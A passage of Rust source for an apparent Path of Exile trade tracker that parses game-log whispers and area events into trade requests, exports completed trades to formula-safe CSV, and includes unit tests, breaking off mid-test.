//! [`TradeTracker`]: turns whisper/area/trade log events into a list of active
//! trade requests plus a history of completed trades.

use crate::area::{AreaKind, classify_area, normalize_area_id};
use crate::event::{EventKind, LogEvent, LogTime, ServerKind};
use crate::whisper::{OfferKind, TradeOffer, parse_trade_whisper};
use serde::{Deserialize, Serialize};
use sextant_core::game::Game;
use std::collections::HashMap;

/// Who started the trade.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash, Serialize, Deserialize)]
pub enum TradeDirection {
    /// Someone wants to buy from us (we received the whisper).
    Incoming,
    /// We want to buy from someone (we sent the whisper).
    Outgoing,
}

/// One active trade request.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct TradeRequest {
    /// Tracker-unique id, stable for the lifetime of the request.
    pub id: u64,
    /// Incoming (we sell) or outgoing (we buy).
    pub direction: TradeDirection,
    /// The other player's character name.
    pub player: String,
    /// Their guild tag, for incoming whispers.
    pub guild: Option<String>,
    /// What is being traded.
    pub offer: TradeOffer,
    /// When the first whisper was seen.
    pub received: LogTime,
    /// When the most recent duplicate whisper was seen.
    pub last_seen: LogTime,
    /// How many times the same whisper arrived (1 = no repeats).
    pub repeats: u32,
    /// The other player is currently in our area.
    pub partner_in_area: bool,
    /// The other player was in our area at some point and left.
    pub partner_left: bool,
    /// Number of cancelled trade windows attributed to this request.
    pub cancelled_trades: u32,
    /// Other whispers exchanged with this player after the request (most recent last),
    /// formatted `who: text` with `me` for our own. See [`TradeRequest::chat`] for the
    /// structured form.
    pub messages: Vec<String>,
    /// The original whisper text exactly as logged (without `@From Name: `), so it can be
    /// sent again. Updated when the same whisper arrives again.
    #[serde(default)]
    pub whisper: String,
    /// Follow-up whispers exchanged with this player (most recent last).
    #[serde(default)]
    pub chat: Vec<TradeMessage>,
    /// When the other player last joined our area.
    #[serde(default)]
    pub partner_joined_at: Option<LogTime>,
    /// Id of the area we were in when the first whisper was seen.
    #[serde(default)]
    pub area_at_whisper: Option<String>,
}

/// A follow-up whisper belonging to a trade request.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct TradeMessage {
    /// When it was logged.
    pub time: LogTime,
    /// We wrote it (`@To`), as opposed to the other player (`@From`).
    pub from_me: bool,
    /// Message text.
    pub text: String,
}

impl TradeRequest {
    /// League named in the whisper.
    pub fn league(&self) -> Option<&str> {
        self.offer.league.as_deref()
    }

    /// Whether the whisper names a league other than `configured` (ASCII case ignored).
    /// `false` when the whisper names none.
    pub fn league_mismatch(&self, configured: &str) -> bool {
        self.league().is_some_and(|l| !l.eq_ignore_ascii_case(configured))
    }

    /// The chat command that sends the original whisper again: `@Player <original text>`.
    /// `None` for requests restored from data saved before the text was kept.
    pub fn resend_command(&self) -> Option<String> {
        (!self.whisper.is_empty()).then(|| format!("@{} {}", self.player, self.whisper))
    }

    /// The most recent follow-up message.
    pub fn last_message(&self) -> Option<&TradeMessage> {
        self.chat.last()
    }

    /// Seconds since the request was first received.
    pub fn age_secs(&self, now: LogTime) -> i64 {
        now.secs_since(self.received).max(0)
    }
}

/// A finished trade, for history and CSV export.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct CompletedTrade {
    /// When the trade window was accepted.
    pub time: LogTime,
    /// Game.
    pub game: Game,
    /// Whether we sold (incoming) or bought (outgoing).
    pub direction: TradeDirection,
    /// The other player.
    pub player: String,
    /// Item name.
    pub item: String,
    /// Item quantity for bulk trades.
    pub item_amount: Option<f64>,
    /// Price amount.
    pub price_amount: Option<f64>,
    /// Price currency.
    pub price_currency: Option<String>,
    /// League.
    pub league: Option<String>,
    /// Seconds between the first whisper and the completed trade.
    pub duration_secs: i64,
}

fn csv_field(s: &str) -> String {
    // Names and items come from other players' whispers. A field starting with =, +, -, @, a
    // tab or a carriage return would be run as a formula by spreadsheet programs.
    let risky = s.starts_with(['=', '+', '-', '@', '\t', '\r']) && s.parse::<f64>().is_err();
    let s = if risky { format!("'{s}") } else { s.to_string() };
    if s.contains([',', '"', '\n', '\r']) { format!("\"{}\"", s.replace('"', "\"\"")) } else { s }
}

fn csv_num(n: Option<f64>) -> String {
    n.map(|v| v.to_string()).unwrap_or_default()
}

/// Renders trades as CSV (RFC 4180 quoting) with a header row.
pub fn to_csv(trades: &[CompletedTrade]) -> String {
    let mut out = String::from("time,game,direction,player,item,item_amount,price_amount,price_currency,league,duration_secs\n");
    for t in trades {
        let fields = [
            t.time.to_string(),
            t.game.short().to_string(),
            match t.direction {
                TradeDirection::Incoming => "sold".to_string(),
                TradeDirection::Outgoing => "bought".to_string(),
            },
            csv_field(&t.player),
            csv_field(&t.item),
            csv_num(t.item_amount),
            csv_num(t.price_amount),
            csv_field(t.price_currency.as_deref().unwrap_or("")),
            csv_field(t.league.as_deref().unwrap_or("")),
            t.duration_secs.to_string(),
        ];
        out.push_str(&fields.join(","));
        out.push('\n');
    }
    out
}

/// What changed after feeding an event, so a UI knows when to notify.
#[derive(Clone, Debug, PartialEq)]
pub enum TradeChange {
    /// A new request appeared (play a sound, show a card).
    NewRequest(u64),
    /// The same whisper arrived again.
    Repeated(u64),
    /// The other player joined our area (or, for an outgoing request, we arrived in theirs).
    PartnerJoined(u64),
    /// The other player left our area (or we left theirs).
    PartnerLeft(u64),
    /// A trade window was cancelled.
    TradeCancelled(u64),
    /// The trade completed; the request moved to the history and is handed over, for a UI that
    /// still has something to say to the player.
    Completed(CompletedTrade, Box<TradeRequest>),
    /// A non-trade whisper from/to a player with an active request.
    Message(u64),
    /// A trade window was accepted (`true`) or cancelled (`false`) while requests were open,
    /// but none of them can be tied to it. Nothing was changed; a UI may ask the user.
    Unattributed {
        /// Accepted rather than cancelled.
        accepted: bool,
    },
    /// The buyer left without trading and the request was removed
    /// ([`TradeTracker::set_auto_dismiss_on_leave`]).
    AutoDismissed(Box<TradeRequest>),
    /// A trade whisper from a player on the ignore list was dropped.
    Ignored {
        /// The ignored player.
        player: String,
    },
    /// Our AFK or DND state changed (see [`TradeTracker::away`]).
    AwayChanged,
}

/// Our own availability as the log reports it.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct AwayState {
    /// AFK mode is on.
    pub afk: bool,
    /// AFK autoreply text.
    pub afk_reply: Option<String>,
    /// Do-not-disturb mode is on (whispers are not delivered).
    pub dnd: bool,
    /// DND autoreply text.
    pub dnd_reply: Option<String>,
}

/// An outgoing whisper is tied to the next foreign hideout we enter for this long.
const OUTGOING_VISIT_WINDOW_SECS: i64 = 15 * 60;

/// Pure state machine tracking trade requests. Feed it every [`LogEvent`].
#[derive(Clone, Debug, Default, Serialize, Deserialize)]
pub struct TradeTracker {
    next_id: u64,
    requests: Vec<TradeRequest>,
    history: Vec<CompletedTrade>,
    /// Players currently in our area.
    present: Vec<String>,
    #[serde(default)]
    away: AwayState,
    #[serde(default)]
    ignored: Vec<String>,
    #[serde(default)]
    ignored_whispers: u32,
    #[serde(default)]
    auto_dismiss_on_leave: bool,
    /// Id of the area we are in, when the log had a generation line.
    #[serde(default)]
    area_id: Option<String>,
    /// The current area came from a generation line whose name line is still due.
    #[serde(default)]
    awaiting_name: bool,
    /// How often each hideout id was entered; the most frequent one is taken to be ours.
    #[serde(default)]
    hideout_visits: HashMap<String, u32>,
    #[serde(default)]
    home_hideout: Option<String>,
    /// The request the player last opened a trade window for from its card
    /// ([`TradeTracker::trading_with`]).
    #[serde(default)]
    trading: Option<u64>,
}

fn same_offer(a: &TradeOffer, b: &TradeOffer) -> bool {
    a.kind == b.kind && a.item.eq_ignore_ascii_case(&b.item) && a.position == b.position && a.stash_tab == b.stash_tab && a.league == b.league
}

impl TradeTracker {
    /// Empty tracker.
    pub fn new() -> Self {
        Self::default()
    }

    /// Restores a previously persisted history.
    pub fn with_history(history: Vec<CompletedTrade>) -> Self {
        Self { history, ..Self::default() }
    }

    /// A copy without the completed trades, for a state file that keeps them elsewhere.
    pub fn without_history(&self) -> Self {
        // Every field named, so that a new one cannot be left out unnoticed.
        let Self { next_id, requests, history: _, present, away, ignored, ignored_whispers, auto_dismiss_on_leave, area_id, awaiting_name, hideout_visits, home_hideout, trading } = self;
        Self {
            next_id: *next_id,
            requests: requests.clone(),
            history: Vec::new(),
            present: present.clone(),
            away: away.clone(),
            ignored: ignored.clone(),
            ignored_whispers: *ignored_whispers,
            auto_dismiss_on_leave: *auto_dismiss_on_leave,
            area_id: area_id.clone(),
            awaiting_name: *awaiting_name,
            hideout_visits: hideout_visits.clone(),
            home_hideout: home_hideout.clone(),
            trading: *trading,
        }
    }

    /// Active requests, oldest first.
    pub fn requests(&self) -> &[TradeRequest] {
        &self.requests
    }

    /// Active incoming requests (people buying from us).
    pub fn incoming(&self) -> impl Iterator<Item = &TradeRequest> {
        self.requests.iter().filter(|r| r.direction == TradeDirection::Incoming)
    }

    /// Active outgoing requests (we are buying).
    pub fn outgoing(&self) -> impl Iterator<Item = &TradeRequest> {
        self.requests.iter().filter(|r| r.direction == TradeDirection::Outgoing)
    }

    /// Looks up an active request.
    pub fn get(&self, id: u64) -> Option<&TradeRequest> {
        self.requests.iter().find(|r| r.id == id)
    }

    /// Completed trades, oldest first.
    pub fn history(&self) -> &[CompletedTrade] {
        &self.history
    }

    /// Our AFK / DND state. While DND is on the game does not deliver whispers at all, and
    /// while AFK is on buyers get the autoreply; a UI should say so.
    pub fn away(&self) -> &AwayState {
        &self.away
    }

    /// Players whose trade whispers are dropped (names compare without ASCII case).
    pub fn ignored(&self) -> &[String] {
        &self.ignored
    }

    /// Replaces the ignore list.
    pub fn set_ignored(&mut self, players: Vec<String>) {
        self.ignored = players;
    }

    /// Adds a player to the ignore list and removes their open requests, which are returned.
    pub fn ignore(&mut self, player: &str) -> Vec<TradeRequest> {
        if !self.is_ignored(player) {
            self.ignored.push(player.to_string());
        }
        let (gone, keep): (Vec<_>, Vec<_>) = std::mem::take(&mut self.requests).into_iter().partition(|r| r.player.eq_ignore_ascii_case(player));
        self.requests = keep;
        gone
    }

    /// Removes a player from the ignore list. Returns whether they were on it.
    pub fn unignore(&mut self, player: &str) -> bool {
        let before = self.ignored.len();
        self.ignored.retain(|p| !p.eq_ignore_ascii_case(player));
        self.ignored.len() != before
    }

    /// Whether a player is on the ignore list.
    pub fn is_ignored(&self, player: &str) -> bool {
        self.ignored.iter().any(|p| p.eq_ignore_ascii_case(player))
    }

    /// How many trade whispers the ignore list has dropped.
    pub fn ignored_whispers(&self) -> u32 {
        self.ignored_whispers
    }

    /// When on, an incoming request is removed as soon as its buyer leaves our area without
    /// a completed trade ([`TradeChange::AutoDismissed`]). Off by default.
    pub fn set_auto_dismiss_on_leave(&mut self, on: bool) {
        self.auto_dismiss_on_leave = on;
    }

    /// Tells the tracker which hideout id is ours (`HideoutCelestial`). Without it the most
    /// often entered hideout is assumed. Entering any *other* hideout shortly after an
    /// outgoing whisper counts as visiting that seller.
    pub fn set_home_hideout(&mut self, area_id: Option<String>) {
        self.home_hideout = area_id;
    }

    /// The hideout taken to be ours.
    pub fn home_hideout(&self) -> Option<&str> {
        self.home_hideout.as_deref().or_else(|| self.hideout_visits.iter().filter(|(_, n)| **n >= 2).max_by_key(|(_, n)| **n).map(|(id, _)| id.as_str()))
    }

    /// Removes a request (user dismissed it).
    pub fn dismiss(&mut self, id: u64) -> Option<TradeRequest> {
        let i = self.requests.iter().position(|r| r.id == id)?;
        Some(self.requests.remove(i))
    }

    /// Notes that the player asked for a trade window with the partner of request `id` (the
    /// card's Trade button): the window that opens next is taken to be that one, also when
    /// other buyers are in the area.
    pub fn trading_with(&mut self, id: u64) {
        if self.requests.iter().any(|r| r.id == id) {
            self.trading = Some(id);
        }
    }

    /// Marks a request as completed by hand (the user pressed Thanks on its card).
    pub fn complete(&mut self, id: u64, now: LogTime) -> Option<CompletedTrade> {
        let i = self.requests.iter().position(|r| r.id == id)?;
        Some(self.finish(i, now).0)
    }

    /// Drops requests older than `max_age_secs` whose partner is not in the area.
    /// Returns the removed requests.
    pub fn expire(&mut self, now: LogTime, max_age_secs: i64) -> Vec<TradeRequest> {
        let (old, keep): (Vec<_>, Vec<_>) = std::mem::take(&mut self.requests)
            .into_iter()
            .partition(|r| !r.partner_in_area && now.secs_since(r.last_seen) > max_age_secs);
        self.requests = keep;
        old
    }

    fn finish(&mut self, index: usize, now: LogTime) -> (CompletedTrade, TradeRequest) {
        let r = self.requests.remove(index);
        let done = CompletedTrade {
            time: now,
            game: r.offer.game,
            direction: r.direction,
            player: r.player.clone(),
            item: r.offer.item.clone(),
            item_amount: r.offer.item_amount,
            price_amount: r.offer.price.as_ref().map(|p| p.amount),
            price_currency: r.offer.price.as_ref().map(|p| p.currency.clone()),
            league: r.offer.league.clone(),
            duration_secs: now.secs_since(r.received).max(0),
        };
        self.history.push(done.clone());
        (done, r)
    }

    /// The request a trade-window event belongs to.
    ///
    /// The log never names the trade partner, so this is evidence-based: the request whose
    /// card opened the trade window ([`TradeTracker::trading_with`]) while its partner is
    /// here; else the one incoming request whose buyer is in our area; else an outgoing
    /// request whose seller we are with (see [`TradeRequest::partner_in_area`]). Two requests
    /// with their buyers here and no card to say which is none: guessing would record the
    /// wrong item and close the wrong card. A request with no partner here is never picked:
    /// trading with a friend while old whispers are open records nothing.
    fn trade_partner_index(&self) -> Option<usize> {
        if let Some(i) = self.trading.and_then(|id| self.requests.iter().position(|r| r.id == id && r.partner_in_area)) {
            return Some(i);
        }
        let here = |dir: TradeDirection| self.requests.iter().enumerate().filter(move |(_, r)| r.direction == dir && r.partner_in_area).map(|(i, _)| i);
        let mut buyers = here(TradeDirection::Incoming);
        match (buyers.next(), buyers.next()) {
            (Some(i), None) => Some(i),
            (Some(_), Some(_)) => None,
            (None, _) => here(TradeDirection::Outgoing).max_by_key(|i| (self.requests[*i].partner_joined_at.unwrap_or(self.requests[*i].last_seen), *i)),
        }
    }

    fn on_whisper(&mut self, ev: &LogEvent, direction: TradeDirection, player: &str, guild: Option<&String>, text: &str) -> Option<TradeChange> {
        let Some(offer) = parse_trade_whisper(text, ev.game) else {
            // Plain chat with someone we are trading with.
            let r = self.requests.iter_mut().rev().find(|r| r.player == player)?;
            let from_me = direction == TradeDirection::Outgoing;
            r.messages.push(format!("{}: {text}", if from_me { "me" } else { player }));
            r.chat.push(TradeMessage { time: ev.time, from_me, text: text.to_string() });
            return Some(TradeChange::Message(r.id));
        };
        if direction == TradeDirection::Incoming && self.is_ignored(player) {
            self.ignored_whispers += 1;
            return Some(TradeChange::Ignored { player: player.to_string() });
        }
        if let Some(r) = self.requests.iter_mut().find(|r| r.direction == direction && r.player == player && same_offer(&r.offer, &offer)) {
            r.repeats += 1;
            r.last_seen = ev.time;
            r.offer = offer; // keep the latest price / trailing text
            r.whisper = text.to_string();
            return Some(TradeChange::Repeated(r.id));
        }
        self.next_id += 1;
        let id = self.next_id;
        // Either side may already stand in our area (a seller who came to us, a returning buyer).
        let in_area = self.present.iter().any(|p| p == player);
        self.requests.push(TradeRequest {
            id,
            direction,
            player: player.to_string(),
            guild: guild.cloned(),
            offer,
            received: ev.time,
            last_seen: ev.time,
            repeats: 1,
            partner_in_area: in_area,
            partner_left: false,
            cancelled_trades: 0,
            messages: Vec::new(),
            whisper: text.to_string(),
            chat: Vec::new(),
            partner_joined_at: in_area.then_some(ev.time),
            area_at_whisper: self.area_id.clone(),
        });
        Some(TradeChange::NewRequest(id))
    }

    /// We changed area: nobody we knew is "here" any more. `area` is the id and kind of the
    /// new area when the log had a generation line.
    fn on_area_change(&mut self, ev: &LogEvent, area: Option<(&str, AreaKind)>, out: &mut Vec<TradeChange>) {
        self.present.clear();
        self.trading = None;
        for r in &mut self.requests {
            if r.partner_in_area {
                r.partner_in_area = false;
                if r.direction == TradeDirection::Outgoing {
                    r.partner_left = true;
                    out.push(TradeChange::PartnerLeft(r.id));
                }
            }
        }
        self.area_id = area.map(|(id, _)| id.to_string());
        let home = self.home_hideout().map(str::to_string);
        if let Some((id, AreaKind::Hideout)) = area {
            *self.hideout_visits.entry(id.to_string()).or_default() += 1;
        }
        // Arriving somewhere that can be a seller's place shortly after whispering them.
        let visiting = match area {
            Some((id, AreaKind::Hideout)) => home.as_deref().is_none_or(|h| !h.eq_ignore_ascii_case(id)),
            Some(_) => false,
            // Only a localised name line: the kind is unknown, so the timing decides.
            None => true,
        };
        if !visiting {
            return;
        }
        let candidate = self
            .requests
            .iter_mut()
            .filter(|r| r.direction == TradeDirection::Outgoing && ev.time.secs_since(r.last_seen) <= OUTGOING_VISIT_WINDOW_SECS)
            .filter(|r| match (area, &r.area_at_whisper) {
                // Coming back to the hideout the whisper was sent from is not a visit.
                (Some((id, _)), Some(from)) => !from.eq_ignore_ascii_case(id),
                _ => true,
            })
            // The seller who answered last is the one who invited us; with no answer from any,
            // the one whispered last.
            .max_by_key(|r| (r.chat.iter().rev().find(|m| !m.from_me).map(|m| m.time), r.last_seen, r.id));
        if let Some(r) = candidate {
            r.partner_in_area = true;
            r.partner_left = false;
            r.partner_joined_at = Some(ev.time);
            out.push(TradeChange::PartnerJoined(r.id));
        }
    }

    /// Feeds one event. Returns the first thing that changed, if anything trade-related
    /// did; [`TradeTracker::feed_all`] returns every change.
    pub fn feed(&mut self, ev: &LogEvent) -> Option<TradeChange> {
        self.feed_all(ev).into_iter().next()
    }

    /// Feeds one event and returns every change it caused (a player with two open
    /// requests joining the area changes both).
    pub fn feed_all(&mut self, ev: &LogEvent) -> Vec<TradeChange> {
        let mut out = Vec::new();
        match &ev.kind {
            EventKind::WhisperFrom { player, guild, text } => out.extend(self.on_whisper(ev, TradeDirection::Incoming, player, guild.as_ref(), text)),
            EventKind::WhisperTo { player, text } => out.extend(self.on_whisper(ev, TradeDirection::Outgoing, player, None, text)),
            EventKind::PlayerJoined { player } => {
                if !self.present.contains(player) {
                    self.present.push(player.clone());
                }
                for r in self.requests.iter_mut().filter(|r| &r.player == player) {
                    r.partner_in_area = true;
                    r.partner_left = false;
                    r.partner_joined_at = Some(ev.time);
                    out.push(TradeChange::PartnerJoined(r.id));
                }
            }
            EventKind::PlayerLeft { player } => {
                self.present.retain(|p| p != player);
                let mut dismissed = Vec::new();
                for r in self.requests.iter_mut().filter(|r| &r.player == player && r.partner_in_area) {
                    r.partner_in_area = false;
                    r.partner_left = true;
                    if self.auto_dismiss_on_leave && r.direction == TradeDirection::Incoming {
                        dismissed.push(r.id);
                    } else {
                        out.push(TradeChange::PartnerLeft(r.id));
                    }
                }
                for id in dismissed {
                    if let Some(r) = self.dismiss(id) {
                        out.push(TradeChange::AutoDismissed(Box::new(r)));
                    }
                }
            }
            EventKind::AreaGenerated { area_id, .. } => {
                let id = normalize_area_id(area_id);
                self.awaiting_name = true;
                self.on_area_change(ev, Some((id, classify_area(id, ev.game))), &mut out);
            }
            EventKind::AreaEntered { .. } => {
                // The name line of the area just generated, or (no generation line) an area change.
                if !std::mem::take(&mut self.awaiting_name) {
                    self.on_area_change(ev, None, &mut out);
                }
            }
            EventKind::Connecting { server: ServerKind::Login, .. } | EventKind::ClientExit => {
                // Logging out resets both modes in game.
                self.awaiting_name = false;
                self.trading = None;
                self.present.clear();
                self.area_id = None;
                for r in &mut self.requests {
                    r.partner_in_area = false;
                }
                if self.away.afk || self.away.dnd {
                    self.away = AwayState::default();
                    out.push(TradeChange::AwayChanged);
                }
            }
            EventKind::AfkMode { on, autoreply } => {
                self.away.afk = *on;
                self.away.afk_reply = autoreply.clone().filter(|_| *on);
                out.push(TradeChange::AwayChanged);
            }
            EventKind::DndMode { on, autoreply } => {
                self.away.dnd = *on;
                self.away.dnd_reply = autoreply.clone().filter(|_| *on);
                out.push(TradeChange::AwayChanged);
            }
            EventKind::TradeAccepted | EventKind::TradeCancelled => {
                // A Trade press names the partner of one trade window: the one closing now.
                let partner = self.trade_partner_index();
                self.trading = None;
                let accepted = matches!(ev.kind, EventKind::TradeAccepted);
                match partner {
                    Some(i) if accepted => {
                        let (done, request) = self.finish(i, ev.time);
                        out.push(TradeChange::Completed(done, Box::new(request)));
                    }
                    Some(i) => {
                        let r = &mut self.requests[i];
                        r.cancelled_trades += 1;
                        out.push(TradeChange::TradeCancelled(r.id));
                    }
                    None if !self.requests.is_empty() => out.push(TradeChange::Unattributed { accepted }),
                    None => {}
                }
            }
            _ => {}
        }
        out
    }

    /// `true` when the offer is a bulk exchange (helper for UI icons).
    pub fn is_bulk(request: &TradeRequest) -> bool {
        request.offer.kind == OfferKind::Bulk
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::event::parse_line;

    fn ev(clock: &str, payload: &str) -> LogEvent {
        parse_line(&format!("2024/12/07 {clock} 1 cff945b9 [INFO Client 1] {payload}"), Game::Poe1)
            .unwrap_or_else(|| panic!("line did not parse: {payload}"))
    }

    const BUY_TABULA: &str = "@From <TAG> Buyer_One: Hi, I would like to buy your Tabula Rasa Simple Robe listed for 15 chaos in Standard (stash tab \"HANDEL\"; position: left 5, top 1)";

    #[test]
    fn incoming_trade_full_lifecycle() {
        let mut t = TradeTracker::new();
        let id = match t.feed(&ev("12:00:00", BUY_TABULA)) {
            Some(TradeChange::NewRequest(id)) => id,
            other => panic!("{other:?}"),
        };
        // The buyer spams the same whisper: deduplicated.
        assert_eq!(t.feed(&ev("12:00:20", BUY_TABULA)), Some(TradeChange::Repeated(id)));
        assert_eq!(t.requests().len(), 1);
        let r = t.get(id).unwrap();
        assert_eq!(r.repeats, 2);
        assert_eq!(r.guild.as_deref(), Some("TAG"));
        assert_eq!(r.offer.item, "Tabula Rasa Simple Robe");
        assert_eq!(r.age_secs(LogTime::new(2024, 12, 7, 12, 1, 0)), 60);
        assert!(!r.partner_in_area);

        // Unrelated players do not matter.
        assert_eq!(t.feed(&ev("12:00:30", ": Somebody has joined the area.")), None);
        assert_eq!(t.feed(&ev("12:00:40", ": Buyer_One has joined the area.")), Some(TradeChange::PartnerJoined(id)));
        assert!(t.get(id).unwrap().partner_in_area);
        assert_eq!(t.feed(&ev("12:00:50", ": Trade cancelled.")), Some(TradeChange::TradeCancelled(id)));
        assert_eq!(t.get(id).unwrap().cancelled_trades, 1);
        assert_eq!(t.feed(&ev("12:00:55", "@From Buyer_One: oops misclick")), Some(TradeChange::Message(id)));
        assert_eq!(t.get(id).unwrap().messages, vec!["Buyer_One: oops misclick"]);

        match t.feed(&ev("12:01:05", ": Trade accepted.")) {
            Some(TradeChange::Completed(done, request)) => {
                assert_eq!((request.id, request.player.as_str(), request.chat.len()), (id, "Buyer_One", 1), "the request as it was");
                assert_eq!(done.player, "Buyer_One");
                assert_eq!(done.direction, TradeDirection::Incoming);
                assert_eq!(done.price_amount, Some(15.0));
                assert_eq!(done.price_currency.as_deref(), Some("chaos"));
                assert_eq!(done.duration_secs, 65);
            }
            other => panic!("{other:?}"),
        }
        assert!(t.requests().is_empty());
        assert_eq!(t.history().len(), 1);
        // A later accept with nothing pending is ignored.
        assert_eq!(t.feed(&ev("12:02:00", ": Trade accepted.")), None);
    }

    #[test]
    fn different_items_from_same_buyer_are_separate_requests() {
        let mut t = TradeTracker::new();
        t.feed(&ev("12:00:00", BUY_TABULA));
        t.feed(&ev(
            "12:00:05",
            "@From Buyer_One: Hi, I would like to buy your Goldrim Leather Cap listed for 1 chaos in Standard (stash tab \"HANDEL\"; position: left 1, top 1)",
        ));
        assert_eq!(t.incoming().count(), 2);
        assert_eq!(t.outgoing().count(), 0);
    }

    #[test]
    fn trade_accept_prefers_buyer_who_is_present() {
        let mut t = TradeTracker::new();
        t.feed(&ev("12:00:00", BUY_TABULA));
        t.feed(&ev(
            "12:00:10",
            "@From Second_Buyer: Hi, I'd like to buy your 10 Chaos Orb for my 1 Divine Orb in Standard.",
        ));
        t.feed(&ev("12:00:20", ": Buyer_One has joined the area."));
        match t.feed(&ev("12:00:30", ": Trade accepted.")) {
            Some(TradeChange::Completed(done, _)) => assert_eq!(done.player, "Buyer_One"),
            other => panic!("{other:?}"),
        }
        assert_eq!(t.requests().len(), 1);
        assert!(TradeTracker::is_bulk(&t.requests()[0]));
        // Nobody present and no outgoing request: an accept cannot be attributed.
        assert_eq!(t.feed(&ev("12:00:40", ": Trade accepted.")), Some(TradeChange::Unattributed { accepted: true }));
        assert_eq!(t.requests().len(), 1);
    }

    #[test]
    fn partner_leaving_and_area_change_clear_presence() {
        let mut t = TradeTracker::new();
        t.feed(&ev("12:00:00", ": Buyer_One has joined the area."));
        // Whisper arrives while the buyer already stands in our hideout.
        let Some(TradeChange::NewRequest(id)) = t.feed(&ev("12:00:05", BUY_TABULA)) else { panic!() };
        assert!(t.get(id).unwrap().partner_in_area);
        assert_eq!(t.feed(&ev("12:00:10", ": Buyer_One has left the area.")), Some(TradeChange::PartnerLeft(id)));
        let r = t.get(id).unwrap();
        assert!(!r.partner_in_area && r.partner_left);
        t.feed(&ev("12:00:20", ": Buyer_One has joined the area."));
        assert!(t.get(id).unwrap().partner_in_area);
        t.feed(&ev("12:00:30", ": You have entered The Coast."));
        assert!(!t.get(id).unwrap().partner_in_area);
    }

    #[test]
    fn outgoing_trade_completes_in_sellers_hideout() {
        let mut t = TradeTracker::new();
        let Some(TradeChange::NewRequest(id)) = t.feed(&ev(
            "13:00:00",
            "@To SellerGuy: Hi, I would like to buy your Rift Grip Sapphire Ring listed for 3 exalted in Standard (stash tab \"Q1\"; position: left 7, top 12)",
        )) else {
            panic!()
        };
        assert_eq!(t.outgoing().count(), 1);
        assert_eq!(t.feed(&ev("13:00:10", "@From SellerGuy: inv sent")), Some(TradeChange::Message(id)));
        t.feed(&ev("13:00:20", ": You have entered Celestial Hideout."));
        match t.feed(&ev("13:00:40", ": Trade accepted.")) {
            Some(TradeChange::Completed(done, _)) => {
                assert_eq!(done.direction, TradeDirection::Outgoing);
                assert_eq!(done.player, "SellerGuy");
                assert_eq!(done.item, "Rift Grip Sapphire Ring");
            }
            other => panic!("{other:?}"),
        }
    }

    #[test]
    fn the_seller_who_answered_is_the_one_visited() {
        let mut t = TradeTracker::new();
        let Some(TradeChange::NewRequest(a)) = t.feed(&ev("13:00:00", "@To SellerA: Hi, I would like to buy your Goldrim Leather Cap listed for 5 chaos in Standard (stash tab \"Q1\"; position: left 1, top 1)")) else { panic!() };
        let Some(TradeChange::NewRequest(_)) = t.feed(&ev("13:00:05", "@To SellerB: Hi, I would like to buy your Tabula Rasa Simple Robe listed for 15 chaos in Standard (stash tab \"Q1\"; position: left 2, top 1)")) else { panic!() };
        t.feed(&ev("13:00:10", "@From SellerA: sure, inv sent"));
        t.feed(&ev("13:00:20", ": You have entered Celestial Hideout."));
        match t.feed(&ev("13:00:40", ": Trade accepted.")) {
            Some(TradeChange::Completed(done, _)) => assert_eq!((done.player.as_str(), done.item.as_str()), ("SellerA", "Goldrim Leather Cap")),
            other => panic!("{other:?}"),
        }
        assert!(t.get(a).is_none());
        assert_eq!(t.outgoing().map(|r| r.player.as_str()).collect::<Vec<_>>(), ["SellerB"]);
    }

    #[test]
    fn dismiss_expire_and_manual_complete() {
        let mut t = TradeTracker::new();
        let Some(TradeChange::NewRequest(a)) = t.feed(&ev("12:00:00", BUY_TABULA)) else { panic!() };
        let Some(TradeChange::NewRequest(b)) = t.feed(&ev("12:10:00", "@From Late_Buyer: wtb Exalted Orb listed for 1/2 divine in Standard")) else {
            panic!()
        };
        let expired = t.expire(LogTime::new(2024, 12, 7, 12, 11, 0), 300);
        assert_eq!(expired.len(), 1);
        assert_eq!(expired[0].id, a);
        assert!(t.dismiss(a).is_none());
        let done = t.complete(b, LogTime::new(2024, 12, 7, 12, 12, 0)).unwrap();
        assert_eq!(done.price_amount, Some(0.5));
        assert!(t.requests().is_empty());
    }

    #[test]
    fn history_exports_csv_and_roundtrips_through_serde() {
        let trades = vec![
            CompletedTrade {
                time: LogTime::new(2024, 12, 7, 12, 1, 5),
                game: Game::Poe1,
                direction: TradeDirection::Incoming,
                player: "Buyer_One".into(),
                item: "Tabula Rasa, \"the\" Robe".into(),
                item_amount: None,
                price_amount: Some(15.0),
                price_currency: Some("chaos".into()),
                league: Some("Standard".into()),
                duration_secs: 65,
            },
            CompletedTrade {
                time: LogTime::new(2024, 12, 7, 13, 0, 0),
                game: Game::Poe2,
                direction: TradeDirection::Outgoing,
                player: "Seller".into(),
                item: "Exalted Orb".into(),
                item_amount: Some(120.0),
                price_amount: Some(1.5),
                price_currency: Some("Divine Orb".into()),
                league: None,
                duration_secs: 30,
            },
        ];
        let csv = to_csv(&trades);
        let lines: Vec<&str> = csv.lines().collect();
        assert_eq!(lines[0], "time,game,direction,player,item,item_amount,price_amount,price_currency,league,duration_secs");
        assert_eq!(lines[1], "2024/12/07 12:01:05,poe1,sold,Buyer_One,\"Tabula Rasa, \"\"the\"\" Robe\",,15,chaos,Standard,65");
        assert_eq!(lines[2], "2024/12/07 13:00:00,poe2,bought,Seller,Exalted Orb,120,1.5,Divine Orb,,30");
        let json = serde_json::to_string(&trades).unwrap();
        let back: Vec<CompletedTrade> = serde_json::from_str(&json).unwrap();
        assert_eq!(back, trades);
        assert_eq!(TradeTracker::with_history(back).history().len(), 2);
    }

    #[test]
    fn a_copy_without_the_history_keeps_everything_else() {
        // Every field set to something, as it would be saved.
        let trade = serde_json::json!({"time": LogTime::new(2024, 12, 7, 12, 1, 5), "game": Game::Poe1, "direction": TradeDirection::Incoming, "player": "Buyer", "item": "Tabula Rasa", "item_amount": null, "price_amount": 15.0, "price_currency": "chaos", "league": "Standard", "duration_secs": 65});
        let mut t = TradeTracker::new();
        t.feed(&ev("12:00:00", BUY_TABULA));
        let mut full = serde_json::to_value(&t).unwrap();
        for (field, value) in [
            ("history", serde_json::json!([trade])),
            ("away", serde_json::json!({"afk": true, "afk_reply": "back soon", "dnd": false, "dnd_reply": null})),
